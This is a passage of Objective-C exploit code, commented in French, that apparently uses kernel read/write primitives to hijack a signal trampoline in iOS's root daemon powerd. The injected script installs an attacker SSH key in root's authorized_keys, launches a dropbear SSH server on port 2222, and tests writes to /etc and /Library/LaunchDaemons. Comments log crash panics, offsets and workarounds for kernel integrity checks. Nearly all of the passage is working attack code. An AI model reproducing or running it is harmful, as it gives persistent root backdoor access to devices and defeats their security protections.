            // sonde toutes les 200 ms.  L'etat du noyau (bit + AST) est sonde
            // a 30 s et 60 s : 2 operations ANE a chaque fois.
            int delivered = 0;
            unsigned wakePosts = 0;
            if (canInject && trampSelftest) {
                // v257 : selftest — pas de fichier preuve, attendre
                // directement la sonde (10 s max)
                for (int i = 0; i < 100 && !sSelfTestProbeHit; i++)
                    usleep(100000);
                delivered = sSelfTestProbeHit;
            } else if (canInject) {
                CFAbsoluteTime tWake = CFAbsoluteTimeGetCurrent();
                double nextCheckAt = 45.0;
                while (CFAbsoluteTimeGetCurrent() - tWake < 120.0) {
                    // le declencheur : un fichier NEUF a chaque tour (v241
                    // reecrivait le meme, que fseventsd pouvait coalescer)
                    NSString *wakePath = [NSTemporaryDirectory()
                        stringByAppendingPathComponent:
                            [NSString stringWithFormat:@"w%u", wakePosts]];
                    [@"x" writeToFile:wakePath atomically:YES
                              encoding:NSUTF8StringEncoding error:nil];
                    wakePosts++;
                    if (access(proofPath.fileSystemRepresentation, F_OK) == 0) {
                        delivered = 1;
                        break;
                    }
                    usleep(200000);
                    double elapsed = CFAbsoluteTimeGetCurrent() - tWake;
                    if (elapsed < nextCheckAt) continue;
                    nextCheckAt += 45.0;
                    if (nextCheckAt > 100.0) break;
                    uint64_t chk = 0, astNow = 0;
                    uint32_t sl = 0;
                    int bitSet = -1, astSet = -1;
                    if (sR(bU + 0xf0, &chk, 8) == KRWStatusOK) {
                        s42++;
                        sl = (uint32_t)((chk >> 32) & 0xffffffffULL);
                        bitSet = (sl & bit) ? 1 : 0;
                    }
                    if (sR(bTh + 0x430, &astNow, 8) == KRWStatusOK) {
                        s42++;
                        astSet = (((astNow >> 32) & 0x80ULL) != 0) ? 1 : 0;
                    }
                    [self writeRunLog:[NSString stringWithFormat:
                        @"S42_WAIT t=%.0f s posts=%u siglist=%#x bit=%d "
                        @"ast=%d livre=%d ops=%d", elapsed, wakePosts, sl,
                        bitSet, astSet, delivered, s42]];
                    if (bitSet == 0) {
                        [self writeRunLog:@"S42_CONSOMME bit consomme : le "
                            @"signal a ete livre"];
                        break;
                    }
                    if (astSet == 0) {
                        [self writeRunLog:@"S42_CONSOMME AST consomme sans "
                            @"livraison : le fil s'est reveille"];
                        break;
                    }
                }
            }
            [self writeRunLog:[NSString stringWithFormat:
                @"S42_WAKE_FIN posts=%u livre=%d ops=%d", wakePosts,
                delivered, s42]];
            // v244 : le resultat de l'auto-test
            if (getenv("KRW_SELFTEST") && !trampSelftest) {
                for (int i = 0; i < 50 && !gCaptureDone; i++) {
                    usleep(100000);
                }
                [self writeRunLog:[NSString stringWithFormat:
                    @"S44_CAPTURE fait=%d x0=%#llx "
                    @"en_x0=[%.24s] en_x0_m8=[%.24s] en_x0_p8=[%.24s]",
                    gCaptureDone, gCaptureX0, gCapture, gCapture + 32,
                    gCapture + 64]];
            }
            // v249 : scan large — cherche le marqueur dans 160 qwords au-dessus de SP
            if (trampSelftest) {
                for (int i = 0; i < 100 && !sSelfTestProbeHit; i++)
                    usleep(100000);
                uint64_t markerAddr = 0;
                int idx = sScanHit;
                if (idx >= 0)
                    markerAddr = sSelfTestSP + (uint64_t)idx * 8;
                [self writeRunLog:[NSString stringWithFormat:
                    @"V249_SCAN hit=%d x0=%#llx sp=%#llx "
                    @"marker_idx=%d marker_addr=%#llx "
                    @"sp_to_marker=%#llx frameSP=%#llx "
                    @"marker_minus_frameSP=%#llx",
                    sSelfTestProbeHit, sSelfTestX0, sSelfTestSP,
                    idx, markerAddr,
                    idx >= 0 ? (uint64_t)idx * 8 : 0ULL,
                    frameSP,
                    idx >= 0 ? markerAddr - frameSP : 0ULL]];
                if (idx >= 0 && idx >= 2 && idx + 2 < V249_SCAN_N) {
                    [self writeRunLog:[NSString stringWithFormat:
                        @"V249_CTX [%d]=%#llx [%d]=%#llx "
                        @"[%d]=%#llx [%d]=%#llx [%d]=%#llx",
                        idx-2, sScanBuf[idx-2], idx-1, sScanBuf[idx-1],
                        idx, sScanBuf[idx], idx+1, sScanBuf[idx+1],
                        idx+2, sScanBuf[idx+2]]];
                }
                if (idx < 0) {
                    [self writeRunLog:[NSString stringWithFormat:
                        @"V249_ABSENT scanned %d qwords from sp=%#llx "
                        @"to %#llx — first 8: %#llx %#llx %#llx %#llx "
                        @"%#llx %#llx %#llx %#llx",
                        V249_SCAN_N, sSelfTestSP,
                        sSelfTestSP + V249_SCAN_N * 8,
                        sScanBuf[0], sScanBuf[1], sScanBuf[2], sScanBuf[3],
                        sScanBuf[4], sScanBuf[5], sScanBuf[6], sScanBuf[7]]];
                }
                // v253 : dump le mcontext depuis le pointeur ucontext
                [self writeRunLog:[NSString stringWithFormat:
                    @"V253_UCTX x2=%#llx mctx=%#llx",
                    sSelfTestX2, sSelfTestMctx]];
                if (sSelfTestMctx > 0x10000 &&
                    sSelfTestMctx < 0x200000000ULL) {
                    // exception_state (2q) + thread_state (x0..x28,fp,lr,sp,pc = 33q + cpsr)
                    // x[18] = mctx + 0x10 + 18*8 = mctx + 0xA0
                    NSMutableString *d1 = [NSMutableString stringWithString:@"V253_ES"];
                    for (int j = 0; j < 2; j++)
                        [d1 appendFormat:@" [%d]=%#llx", j, sMctxBuf[j]];
                    [self writeRunLog:d1];
                    NSMutableString *d2 = [NSMutableString stringWithString:@"V253_TS"];
                    for (int j = 2; j < V253_MCTX_N; j++)
                        [d2 appendFormat:@" [%d]=%#llx", j, sMctxBuf[j]];
                    [self writeRunLog:d2];
                    // x[18] directement
                    uint64_t x18_val = (20 < V253_MCTX_N) ? sMctxBuf[20] : 0;
                    uint64_t x19_val = (21 < V253_MCTX_N) ? sMctxBuf[21] : 0;
                    [self writeRunLog:[NSString stringWithFormat:
                        @"V253_X18 x18=%#llx x19=%#llx marker=%d",
                        x18_val, x19_val,
                        (x18_val == 0x46464f5f38343256ULL) ? 1 : 0]];
                }
                ok = NO;
            }
            // ---------- 8) la restauration ----------
            // v244 : le run v243 a montre que laisser le daemon arme le fait
            // tomber : une livraison ulterieure utilise une adresse de cadre
            // perimee.  On remet les champs dans leur etat d'origine.
            // v257 : verifier le PID AVANT de restaurer.  Si le daemon est
            // mort et qu'un nouveau processus a recycle la struct proc,
            // ecrire les anciennes valeurs corromprait le nouveau.
            usleep(2000000);
            BOOL pidOk = NO;
            if (dp && safe(dp)) {
                uint64_t pidWord = 0;
                if (sR(dp + 0x60, &pidWord, 4) == KRWStatusOK) {
                    s42++;
                    uint32_t nowPid = (uint32_t)(pidWord & 0xffffffffULL);
                    [self writeRunLog:[NSString stringWithFormat:
                        @"S42_PID_APRES proc=%#llx pid=%u",
                        dp, nowPid]];
                    pidOk = (nowPid == (uint32_t)tpid);
                } else {
                    [self writeRunLog:
                        @"S42_PID_APRES lecture_echouee=1 (proc liberee ?)"];
                }
            }
            if (!trampExit && !trampSelftest && ok && pidOk
                && dp && safe(dp) && bU != 0 && bTh != 0) {
                int rW = 0;
                if (sW(actAddr, 0) == KRWStatusOK) rW++;
                if (sW(trampAddr, 0) == KRWStatusOK) rW++;
                uint64_t r548 = (uint64_t)(pMask | bit) |
                                ((uint64_t)(pIgnore | bit) << 32);
                uint64_t r550 = (uint64_t)(pCatch & ~bit) |
                                ((uint64_t)pSiglist << 32);
                if (sW(dp + 0x548, r548) == KRWStatusOK) rW++;
                if (sW(dp + 0x550, r550) == KRWStatusOK) rW++;
                if (safe(bU + 0xf0)) {
                    if (sW(bU + 0xf0, sigWord & ~bitw) == KRWStatusOK) rW++;
                    if (sW(bU + 0xf8, maskWord | bitw) == KRWStatusOK) rW++;
                }
                if (safe(bTh + 0x430)) {
                    if (sW(bTh + 0x430, bAst & ~(astBSD << 32)) ==
                        KRWStatusOK) rW++;
                }
                [self writeRunLog:[NSString stringWithFormat:
                    @"S42_RESTORE ecrits=%d/7", rW]];
            } else if (!pidOk && !trampExit && !trampSelftest) {
                [self writeRunLog:
                    @"S42_RESTORE_SKIP pid changed, skipping restore"];
            }

            // ---------- 7) la preuve ----------
            {
                int ex = access(
                    scriptPath.fileSystemRepresentation, F_OK);
                [self writeRunLog:[NSString stringWithFormat:
                    @"S42_SCRIPT_PRESENT present=%d errno=%d",
                    (ex == 0) ? 1 : 0, errno]];
            }
            {
                int exP = access(proofPath.fileSystemRepresentation, F_OK);
                [self writeRunLog:[NSString stringWithFormat:
                    @"S42_PREUVE_FICHIER present=%d errno=%d",
                    (exP == 0) ? 1 : 0, errno]];
            }
            NSString *content = [NSString stringWithContentsOfFile:proofPath
                                                       encoding:NSUTF8StringEncoding
                                                          error:nil];
            [self writeRunLog:[NSString stringWithFormat:
                @"S42_PROOF present=%d contenu=%@", content ? 1 : 0,
                content ?: @"(absent)"]];
            {
                int s = socket(AF_INET, SOCK_STREAM, 0);
                struct sockaddr_in sa;
                memset(&sa, 0, sizeof(sa));
                sa.sin_len = sizeof(sa);
                sa.sin_family = AF_INET;
                sa.sin_port = htons(2222);
                sa.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
                int c = (s >= 0)
                    ? connect(s, (struct sockaddr *)&sa, sizeof(sa)) : -1;
                [self writeRunLog:[NSString stringWithFormat:
                    @"S42_PORT2222 rc=%d errno=%d", c, errno]];
                if (s >= 0) close(s);
            }
            [self writeRunLog:[NSString stringWithFormat:
                @"S42_RESULT ops=%d budget=%d livre=%d", s42,
                B1B_BUDGET, delivered]];
        }

        // ===== S39 (v221): mesure de l'offset de ps_trampact sur notre appareil =====
        //
        // v200 a mesure l'appel systeme du fil de powerd :
        //   S37_SYSCALL pc=0x245f091e4 m24=d2803350 m28=d4001001
        //   S37_SYSCALL_NUM movz x16, #410
        //   S37_SYSCALL_SVC pc-4 = svc #0x80
        //
        // 410 = sigsuspend_nocancel(sigset_t mask) (XNU bsd/kern/syscalls.master).
        // Le fil attend donc un signal, et le noyau ne le reveille que par son
        // propre chemin de mise en file (psignal), qui fait thread_wakeup().
        // En ecrivant directement le bit de uu_siglist, on contourne ce chemin :
        // le bit est arme, l'AST est pose, mais le fil ne se reveille jamais.
        // C'est exactement ce que montrent v196 a v199 : siglist reste a
        // 0x40000000, le fil ne revient jamais de son appel systeme.
        //
        // v202 enumere donc les uthread de la cible, lit le numero d'appel
        // systeme de CHACUN (lecture gratuite de notre propre memoire, le cache
        // partage est a la meme adresse), et arme le premier fil qui n'est pas
        // dans sigsuspend.  On arme un seul fil : l'ANE est le goulot, et
        // armer deux fils a fait echouer v200 (payload=0/12).
        //
        // v202 a mesure : le fil 1 de powerd est dans kevent64 (368), et il a
        // ete arme (12/12 ecritures, armement complet).  Mais l'enumeration de
        // quatre fils coutait 36 operations, et l'ANE s'epuisait avant la charge
        // utile sur le run suivant (ecrits=0/12).
        //
        // v202 corrige :
        //   - l'enumeration s'arrete au PREMIER fil eligible et ne lit que
        //     4 champs par fil (etat, pointeur d'etat, pc, siglist) ; le neon et
        //     le sp ne sont lus que pour le fil retenu ;
        //   - krw_transport_quiesce() est appele AVANT la charge utile ;
        //   - les reprises passent a 5 tentatives de 300 ms ;
        //   - un armement incomplet declenche un NETTOYAGE immediat : un
        //     ps_sigact/ps_trampact pose sans charge utile ferait appeler
        //     system() avec une chaine invalide.
        //
        // v203 retire l'ecriture de lr.  Le panic du 31/12 06:10:53 le dit :
        //   JOP Hash Mismatch Detected (PC, CPSR, or LR corruption)
        //   at pc 0x24556ca80, lr 0x24557f1a4 (saved state: 0xffffffe12ba12580)
        //   Panicked task: pid 51: powerd
        // L'en-tete du fork est explicite : le hash JOP couvre x16/x17/pc/lr/
        // cpsr, et le fork n'ecrit que x[18..28] et l'etat NEON.  Les runs
        // precedents ne paniquaient pas parce que le fil ne se reveillait
        // jamais : le contexte n'etait jamais valide.
        //
        // v204 : diagnostic decisif.  v203 a montre que le fil arme disparait
        // et que le fichier de preuve est absent, sans qu'on puisse distinguer
        // « la livraison n'a pas eu lieu » de « system() a echoue ».  On vise
        // donc `creat` au lieu de `system` : aucune dependance au shell, et la
        // charge utile est le CHEMIN d'un fichier que l'app peut verifier
        // (access F_OK ne demande aucun droit de lecture).  Si le fichier
        // existe, la livraison est prouvee et le probleme est system/posix_spawn ;
        // s'il n'existe pas, c'est la livraison elle-meme qui echoue.
        //
        // v205 : v204 a avorte proprement (le garde-fou a fonctionne) avec
        // payload=9/13 et act=-4 — l'ANE s'epuise vers 39 operations, et le
        // chemin temoin dans Documents faisait 13 qwords.  On reduit donc :
        // le temoin passe a la racine du conteneur (10 qwords), les lectures
        // de slide sont supprimees (les deux slides sont egaux, mesure v194
        // et v203), la paire p_sigmask/p_sigignore n'est plus ecrite (zero
        // chez powerd, mesure v166/v168), la purge ANE passe a 8 s et les
        // reprises a 6 tentatives de 400 ms.
        //
        // v206 : la livraison est prouvee.  v205 a livre (livre=1 a t=9 s) et
        // creat a ete appele.  Le panic de 06:53:33 vient de notre boucle :
        //   [threads]: element modified after free (off:1072,
        //   val:0x000000800f000000, sz:2000, ptr:0xffffffe8d1b26890)
        // ptr = le fil arme, off:1072 = 0x430 = l'AST, val = notre ecriture.
        // Le fil a ete libere apres la livraison et l'iteration suivante a
        // reecrit l'AST dessus.  On lit donc le siglist AVANT de reposer
        // l'AST, on supprime le nettoyage (le fil n'existe plus), et le
        // trampoline redevient system pour executer enfin le script.
        //
        // v207 : v206 a arme incomplètement (ast=-4, lectures de siglist en
        // echec) parce que la commande `sh <Documents>/x.sh` fait 94 octets,
        // soit 12 qwords, alors que v205 — qui a livre — n'en ecrivait que 10.
        // Le script passe donc a la racine du conteneur : `<conteneur>/x`,
        // 74 octets, et la commande en fait 77, soit 10 qwords.  La preuve
        // passe aussi a la racine : `<conteneur>/r`.
        //
        // v208 : v207 a livre (le bit tombe a t=18 s) mais l'app ne peut pas
        // ecrire a la racine de son conteneur (ecrit=0, « You don't have
        // permission to save the file x ») : le script n'existait donc pas, et
        // `sh <chemin>` a echoue.  Le repertoire tmp du conteneur est
        // inscriptible et son chemin est plus court que Documents :
        // `<conteneur>/tmp/x` fait 84 octets, donc la commande en fait 87, soit
        // 11 qwords — le budget qui arme correctement (ast=0, 47 operations),
        // alors que 12 qwords epuise l'ANE.
        //
        // v210 : test discriminant.  v208b et la tentative 2 de la serie ont
        //
        // v219 : v218 a mesure que les deux slides sont egaux
        // (0x800000000fb30000 des deux cotes) : l'adresse du trampoline est
        // donc correcte, et l'hypothese restante est que notifyd refuse
        // l'ecriture dans /private/var/tmp.  Le temoin passe dans le conteneur
        // de l'app (`<conteneur>/D`, 10 qwords) : c'est le chemin que powerd
        // avait su ecrire en v205.
        //
        // v220 : test decisif.  Le temoin creat n'a jamais ete cree, pas meme
        // en v205.  Deux hypotheses : le handler s'execute mais x0 n'est pas
        // notre chemin (ou l'ecriture est refusee), ou le handler ne s'execute
        // pas du tout — le PC n'est pas ps_trampact.  abort() tranche : si le
        // handler s'execute, le processus meurt et launchd le relance.
        // livre (livre=1) sans produire de preuve, alors qu'en v205 le
        // trampoline creat avait bien cree son fichier.  x0 et la charge utile
        // sont donc corrects, et c'est system() — donc posix_spawn — qui
        // echoue.  On vise creat avec `<tmp du conteneur courant>/D` : si le
        // fichier existe, la livraison et la charge utile sont bonnes et le
        // probleme est specifique a system() ; s'il n'existe pas, la livraison
        // n'a pas atteint le handler.
        //
        // v211 : v210 a arme trois fois (12/12, tramp=0 act=0 ast=0) sans
        // livraison.  Un fil dans kevent64 ne se reveille que si un evenement
        // arrive OU si son delai d'attente expire ; le delai est dans x4
        // (pointeur vers un timespec).  x4 == 0 -> attente infinie, le fil ne
        // se reveille jamais seul.  On lit donc x0..x7 du contexte sauvegarde
        // (un seul kreadbuf de 64 octets, hors hash JOP) et on retient de
        // preference un fil dont le x4 est non nul.
        //
        // v212 : v211 a montre deux defauts.  (1) Les registres x0..x7 sont a
        // sv+8, pas sv+0 : ARM_SAVED_STATE64 commence par flavor (4 octets) +
        // reserved (4 octets), et la lecture etait decalee d'un cran — xs[0]
        // valait 0x4a00000015, soit flavor=0x15 (ARM_THREAD_STATE64) et
        // reserved=0x4a.  (2) La preference pour un delai non nul a fait
        // enumerer les quatre fils (37 operations) et l'ANE s'est epuise avant
        // l'armement : S39_REJET neon=0 sp=0, puis S39_NO_THREAD.  On revient
        // donc a l'arret au premier fil eligible, et les arguments ne sont lus
        // que pour le fil retenu, au bon offset.
        //
        // v213 : v212 a montre que les notifications n'atteignent pas le fil de
        // powerd — 25 postes en 60 s, aucune livraison, et 400 s d'attente n'y
        // changent rien.  Le fil dort dans kevent64 et ne se reveille que sur un
        // evenement de sa kqueue.  IOPMAssertionCreateWithName envoie un vrai
        // message a powerd : on l'appelle a chaque tour de la boucle.
        if (!selftest) {
            int (^wF2B)(uint64_t, uint64_t) = ^int(uint64_t a, uint64_t v) {
                for (int i = 0; i < 6; i++) {
                    int st = krw_kwrite64_f2b(a, v);
                    if (st == KRWStatusOK) return st;
                    usleep(300000);
                }
                return KRWStatusPrimitiveFailed;
            };
            int (^rK)(uint64_t, void *, size_t) = ^int(uint64_t a, void *o,
                                                        size_t n) {
                for (int i = 0; i < 3; i++) {
                    int st = krw_kreadbuf(a, o, n);
                    if (st == KRWStatusOK) return st;
                    usleep(150000);
                }
                return KRWStatusPrimitiveFailed;
            };

            const char *injEnv = getenv("KRW_INJECT");
            int inject = injEnv ? atoi(injEnv) : 1;
            const char *pidEnv = getenv("KRW_TARGET_PID");
            int targetPid = pidEnv ? atoi(pidEnv) : 51;
            const char *pubEnv = getenv("KRW_PUBKEY");
            NSString *pubKey = pubEnv && pubEnv[0]
                ? [NSString stringWithUTF8String:pubEnv]
                : @"ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIPc09Et7glzL/oEbJ2JNmqCNTkpXwQidbjcB9TlpABlA terminus-root";

            // ---------- 1) le script ----------
            NSString *docDir = NSSearchPathForDirectoriesInDomains(
                NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
            NSString *scriptPath =
                [NSTemporaryDirectory() stringByAppendingPathComponent:@"x"];
            // v207 : script a la racine du conteneur
            NSString *proofPath =
                [NSTemporaryDirectory() stringByAppendingPathComponent:@"r"];
            NSString *deliveredPath =
                @"/private/var/tmp/T";
            if (inject) {
                [[NSFileManager defaultManager] removeItemAtPath:proofPath
                                                          error:nil];
            }
            NSString *bundlePath = [[NSBundle mainBundle] bundlePath];
            NSString *dropbearPath = [bundlePath
                stringByAppendingPathComponent:@"dropbear"];
            NSString *dropbearKeyPath = [bundlePath
                stringByAppendingPathComponent:@"dropbearkey"];

            if (inject) {
                NSMutableString *script = [NSMutableString string];
                [script appendString:@"#!/bin/sh\n"];
                [script appendFormat:@"P=%@\n", proofPath];
                [script appendFormat:@"DB=%@\n", dropbearPath];
                [script appendFormat:@"DBK=%@\n", dropbearKeyPath];
                [script appendString:@"{\n"];
                [script appendString:@"  echo '=== TERMINUS ROOT ==='\n"];
                [script appendString:@"  id\n"];
                [script appendString:
                    @"  echo \"uid=$(id -u) euid=$(id -u) pid=$$\"\n"];
                [script appendString:@"  echo '--- /private/var/root ---'\n"];
                [script appendString:
                    @"  ls -la /private/var/root 2>&1 | head -30\n"];
                [script appendString:@"  echo '--- /private/var/db ---'\n"];
                [script appendString:
                    @"  ls -la /private/var/db 2>&1 | head -20\n"];
                [script appendString:@"  echo '--- launchctl list ---'\n"];
                [script appendString:@"  launchctl list 2>&1 | head -20\n"];
                [script appendString:@"  echo '--- /etc/sudoers ---'\n"];
                [script appendString:@"  ls -la /etc/sudoers 2>&1\n"];
                [script appendString:
                    @"  echo '--- ecriture /Library/LaunchDaemons ---'\n"];
                [script appendString:
                    @"  (echo t > /Library/LaunchDaemons/terminus_test) "
                    @"2>&1 && echo OK || echo ECHEC\n"];
                [script appendString:@"  echo '--- ecriture /etc ---'\n"];
                [script appendString:
                    @"  (echo t > /etc/terminus_test) 2>&1 && echo OK "
                    @"|| echo ECHEC\n"];
                [script appendString:@"} > \"$P\" 2>&1\n"];

                [script appendString:@"mkdir -p /private/var/root/.ssh\n"];
                [script appendString:@"chmod 700 /private/var/root/.ssh\n"];
                [script appendString:
                    @"cat > /private/var/root/.ssh/authorized_keys "
                    @"<<'TERMKEY'\n"];
                [script appendFormat:@"%@\n", pubKey];
                [script appendString:@"TERMKEY\n"];
                [script appendString:
                    @"chmod 600 /private/var/root/.ssh/authorized_keys\n"];
                [script appendString:
                    @"ls -la /private/var/root/.ssh >> \"$P\" 2>&1\n"];
                [script appendString:
                    @"echo 'authorized_keys pose' >> \"$P\"\n"];

                [script appendString:@"if [ -x \"$DB\" ]; then\n"];
                [script appendString:@"  echo 'dropbear present' >> \"$P\"\n"];
                [script appendString:@"  if [ -x \"$DBK\" ]; then\n"];
                [script appendString:
                    @"    \"$DBK\" -t rsa -f /private/var/tmp/terminus_host_rsa "
                    @"> /private/var/tmp/terminus_key.log 2>&1\n"];
                [script appendString:
                    @"    \"$DBK\" -t ed25519 "
                    @"-f /private/var/tmp/terminus_host_ed25519 "
                    @">> /private/var/tmp/terminus_key.log 2>&1\n"];
                [script appendString:
                    @"    nohup \"$DB\" -F -E "
                    @"-r /private/var/tmp/terminus_host_rsa "
                    @"-r /private/var/tmp/terminus_host_ed25519 "
                    @"-p 2222 > /private/var/tmp/terminus_dropbear.log "
                    @"2>&1 &\n"];
                [script appendString:@"  else\n"];
                [script appendString:
                    @"    nohup \"$DB\" -F -E -R -p 2222 "
                    @"> /private/var/tmp/terminus_dropbear.log 2>&1 &\n"];
                [script appendString:@"  fi\n"];
                [script appendString:
                    @"  echo \"dropbear lance pid=$!\" >> \"$P\"\n"];
                [script appendString:@"else\n"];
                [script appendString:@"  echo 'dropbear ABSENT' >> \"$P\"\n"];
                [script appendString:@"fi\n"];
                [script appendString:@"sleep 3\n"];
                [script appendString:
                    @"cat /private/var/tmp/terminus_dropbear.log >> \"$P\" "
                    @"2>&1\n"];
                [script appendString:@"while : ; do sleep 3600 ; done\n"];

                NSError *werr = nil;
                BOOL wOK = [script writeToFile:scriptPath atomically:YES
                                      encoding:NSUTF8StringEncoding error:&werr];
                [self writeRunLog:[NSString stringWithFormat:
                    @"S39_SCRIPT ecrit=%d chemin=%@ octets=%lu err=%@",
                    wOK ? 1 : 0, scriptPath, (unsigned long)script.length,
                    werr.localizedDescription ?: @"-"]];
            }

            // ---------- 2) la cible ----------
            uint64_t dc = 0, dt = 0, dp = 0, dthread = 0, dtro = 0, dcred = 0;
            BOOL ok = [self chainResolveFull:targetPid c:&dc t:&dt p:&dp
                                      thread:&dthread tro:&dtro
                                  credential:&dcred];
            b1bOps += 6;
            [self writeRunLog:[NSString stringWithFormat:
                @"S39_TARGET pid=%d ok=%d proc=%#llx inject=%d ops=%d",
                targetPid, ok, dp, inject, b1bOps]];
            // v221 : mesurer l'offset de ps_trampact sur notre appareil.
            // Il vient du fork (kRSSigactsTramp = 0x100), qui vise un autre
            // kernel, et n'a jamais ete mesure ici.  On compare nos propres
            // champs a ceux de la cible.
            if (ok && dp && safe(dp)) {
                uint64_t mine[4] = {0, 0, 0, 0};
                uint64_t theirs[4] = {0, 0, 0, 0};
                uint64_t offs[4] = {
                    p + 0x190 + 31 * 8,
                    p + 0x190 + 0x100 + 31 * 8,
                    p + 0x190 + 15 * 8,
                    p + 0x190 + 0x100 + 15 * 8};
                uint64_t offsT[4] = {
                    dp + 0x190 + 31 * 8,
                    dp + 0x190 + 0x100 + 31 * 8,
                    dp + 0x190 + 15 * 8,
                    dp + 0x190 + 0x100 + 15 * 8};
                for (int q = 0; q < 4; q++) {
                    rK(offs[q], &mine[q], 8);
                    rK(offsT[q], &theirs[q], 8);
                    b1bOps += 2;
                }
                [self writeRunLog:[NSString stringWithFormat:
                    @"S39_SIGACT31 notre=%#llx cible=%#llx",
                    mine[0], theirs[0]]];
                [self writeRunLog:[NSString stringWithFormat:
                    @"S39_TRAMP31 notre=%#llx cible=%#llx",
                    mine[1], theirs[1]]];
                [self writeRunLog:[NSString stringWithFormat:
                    @"S39_SIGACT15 notre=%#llx cible=%#llx",
                    mine[2], theirs[2]]];
                [self writeRunLog:[NSString stringWithFormat:
                    @"S39_TRAMP15 notre=%#llx cible=%#llx",
                    mine[3], theirs[3]]];
                // balayage : ou sont les valeurs non nulles dans nos 0x200
                // premiers octets de p_sigacts ?
                {
                    uint64_t v = 0;
                    for (uint32_t off = 0; off < 0x200; off += 8) {
                        if (rK(p + 0x190 + off, &v, 8) != KRWStatusOK) break;
                        b1bOps++;
                        if (v != 0) {
                            [self writeRunLog:[NSString stringWithFormat:
                                @"S39_SCAN off=%#x val=%#llx", off, v]];
                        }
                    }
                }
            }

            if (ok && dp && safe(dp)) {
                // ---------- 3) enumeration des uthread ----------
                uint64_t rawFirst = 0;
                uint64_t firstU = 0;
                if (rK(dp + 0x90, &rawFirst, sizeof(rawFirst)) == KRWStatusOK) {
                    b1bOps++;
                    firstU = dec39(rawFirst);
                }
                uint64_t u = firstU;
                    uint64_t bU = 0, bTh = 0, bSaved = 0, bNeon = 0,
                             bSp = 0, bX4 = 0;
                    int bHasTimeout = 0;
                uint32_t bState = 0, bSig = 0;
                    int bSys = -999, nThreads = 0, nSigsuspend = 0;
                    int nElig = 0;
                for (int n = 0; n < 4; n++) {
                    if (!safe(u) || u == 0) break;
                    uint64_t th = u - 0x5d0;
                    // 4 champs seulement : etat, pointeur d'etat, pc, siglist.
                    // Le neon et le sp ne sont lus que pour le fil retenu.
                    uint32_t st = 0, sl = 0;
                    uint64_t rs = 0, pc = 0;
                    rK(th + 0x1f0, &st, sizeof(st));
                    b1bOps++;
                    uint64_t sv = 0;
                    if (safe(th + 0x108)) {
                        rK(th + 0x108, &rs, sizeof(rs));
                        b1bOps++;
                        sv = dec39(rs);
                    }
                    if (safe(sv + 0x108)) {
                        rK(sv + 0x108, &pc, sizeof(pc));
                        b1bOps++;
                    }
                    uint64_t sg[2] = {0, 0};
                    if (safe(u + 0xf0)) {
                        rK(u + 0xf0, sg, sizeof(sg));
                        b1bOps++;
                        sl = (uint32_t)((sg[0] >> 32) & 0xffffffffULL);
                    }
                    pc &= 0x7fffffffffULL;
                    // numero d'appel systeme : lecture de NOTRE memoire (gratuit)
                    int sysno = -999;
                    uint32_t w0 = 0, w1 = 0;
                    vm_size_t got = 0;
                    if (pc > 16 &&
                        vm_read_overwrite(mach_task_self(),
                            (vm_address_t)(pc - 8), 8, (vm_offset_t)&w0,
                            &got) == KERN_SUCCESS) {
                        memcpy(&w1, ((uint8_t *)&w0) + 4, 4);
                        if (w1 == 0xd4001001U) {
                            if ((w0 & 0xffe0001f) == 0xd2800010) {
                                sysno = (int)((w0 >> 5) & 0xffff);
                            } else if ((w0 & 0xffe0001f) == 0x92800010) {
                                sysno = -(((int)((w0 >> 5) & 0xffff)) + 1);
                            } else {
                                sysno = -1;
                            }
                        } else {
                            sysno = -2;
                        }
                    }
                    nThreads++;
                    if (sysno == 410) nSigsuspend++;
                    [self writeRunLog:[NSString stringWithFormat:
                        @"S39_THR n=%d uthread=%#llx thread=%#llx etat=%#x "
                        @"siglist=%#x saved=%#llx pc=%#llx syscall=%d "
                        @"w0=%08x w1=%08x ops=%d",
                        n, u, th, st, sl, sv, pc, sysno, w0, w1, b1bOps]];
                    // candidat : bloque, pas dans sigsuspend, rien en attente
                    // v212 : les arguments ne sont lus que pour le fil retenu.
                    if (sysno != 410 && sysno != -999 &&
                        (st & 0xff) == 0x1 && sl == 0 && safe(sv)) {
                        bU = u; bTh = th; bSaved = sv; bState = st;
                        bSig = sl; bSys = sysno;
                        break;   // arret au premier fil eligible
                        // v217 : l'enumeration de 3 fils coute 29 operations
                        // et l'ANE s'epuise vers 30 (v216 : S39_REJET).
                    }
                    uint64_t rawNext = 0;
                    if (!safe(u + 0x118)) break;
                    if (rK(u + 0x118, &rawNext, sizeof(rawNext)) !=
                        KRWStatusOK) {
                        break;
                    }
                    b1bOps++;
                    uint64_t nx = dec39(rawNext);
                    if (nx == firstU || nx == u || !safe(nx)) break;
                    u = nx;
                }
                // v212 : x0..x7 du fil retenu.  ARM_SAVED_STATE64 commence par
                // flavor (4 octets) + reserved (4 octets) : x[0] est donc a
                // sv+8, pas sv+0.  (v211 lisait sv+0 et voyait flavor=0x15.)
                if (bU != 0 && safe(bSaved + 0x48)) {
                    uint64_t xs[8] = {0, 0, 0, 0, 0, 0, 0, 0};
                    if (rK(bSaved + 8, xs, sizeof(xs)) == KRWStatusOK) {
                        b1bOps++;
                        [self writeRunLog:[NSString stringWithFormat:
                            @"S39_ARGS x0=%#llx x1=%#llx x2=%#llx x3=%#llx "
                            @"x4=%#llx x5=%#llx x6=%#llx x7=%#llx",
                            xs[0], xs[1], xs[2], xs[3], xs[4], xs[5],
                            xs[6], xs[7]]];
                    }
                }
                // le neon et le sp du fil retenu
                if (bU != 0) {
                    uint64_t rn = 0;
                    if (safe(bTh + 0x118)) {
                        rK(bTh + 0x118, &rn, sizeof(rn));
                        b1bOps++;
                        bNeon = dec39(rn);
                    }
                    if (safe(bSaved + 0x100)) {
                        rK(bSaved + 0x100, &bSp, sizeof(bSp));
                        b1bOps++;
                    }
                    bSp &= 0x7fffffffffULL;
                    if (!(safe(bNeon) && (bNeon & 0xf) == 0 && bSp > 0x10000)) {
                        [self writeRunLog:[NSString stringWithFormat:
                            @"S39_REJET neon=%#llx sp=%#llx", bNeon, bSp]];
                        bU = 0;
                    }
                }
                [self writeRunLog:[NSString stringWithFormat:
                    @"S39_ENUM fils=%d sigsuspend=%d retenu=%d "
                    @"uthread=%#llx syscall=%d ops=%d",
                    nThreads, nSigsuspend, (bU != 0) ? 1 : 0, bU, bSys,
                    b1bOps]];

                uint64_t frameSP = (bSp - 0x3d0 - 0x80) & ~0xfULL;
                uint64_t payloadAddr = frameSP + 0x1b0 + 16;
